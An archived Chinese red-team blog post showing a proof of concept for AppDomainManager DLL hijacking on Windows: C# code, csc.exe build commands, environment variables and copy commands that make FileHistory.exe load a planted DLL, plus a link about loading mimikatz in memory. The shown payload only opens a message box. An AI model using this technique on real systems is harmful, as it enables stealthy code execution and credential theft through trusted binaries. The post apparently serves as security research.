---
title: Tasks
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/Tasks.html
published_at: '2019-07-31'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: <https://gist.github.com/caseysmithrc/4bb34d28fa9d4071596cf2417fee5e37> C#内存加载执行mimikatz 之dll劫持 <https://twitter.com/subTee/status/1157521629695508480>
  <https:/...
license: 版权归原作者所有
content_hash: sha256:b6226757c01d18046734d702c371ff6c6d654ad10d8ecc9bde8c29d68d60a973
---

> **原文标题**：Tasks
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/Tasks.html>
> **发布日期**：2019-07-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/CD450A6C1396CD080BC2012A9183FBCD.jpg)

```stylus
using System;
using System.EnterpriseServices;
using System.Runtime.InteropServices;

public sealed class MyAppDomainManager : AppDomainManager
{

    public override void InitializeNewDomain(AppDomainSetup appDomainInfo)
    {
		System.Windows.Forms.MessageBox.Show("AppDomain - KaBoom!");
		// You have more control here than I am demonstrating. For example, you can set ApplicationBase,
		// Or you can Override the Assembly Resolver, etc...
        return;
    }
}

/*
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /target:library /out:tasks.dll tasks.cs
set APPDOMAIN_MANAGER_ASM=tasks, Version=0.0.0.0, Culture=neutral, PublicKeyToken=null
set APPDOMAIN_MANAGER_TYPE=MyAppDomainManager
set COMPLUS_Version=v4.0.30319
copy tasks.dll C:\Windows\System32\Tasks\tasks.dll
copy tasks.dll C:\Windows\SysWow64\Tasks\tasks.dll
FileHistory /?
*/
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1564582294357.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1564582543206.jpg)

<https://gist.github.com/caseysmithrc/4bb34d28fa9d4071596cf2417fee5e37>

C#内存加载执行mimikatz 之dll劫持

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/151564810161_.pic_hd.jpg)

<https://twitter.com/subTee/status/1157521629695508480>
<https://gist.github.com/caseysmithrc/3a4db14d571e902dc8c2e00fdbb9907f>
<https://gist.github.com/demonsec666/644c6905cabe405364efe2ceea29e30c>
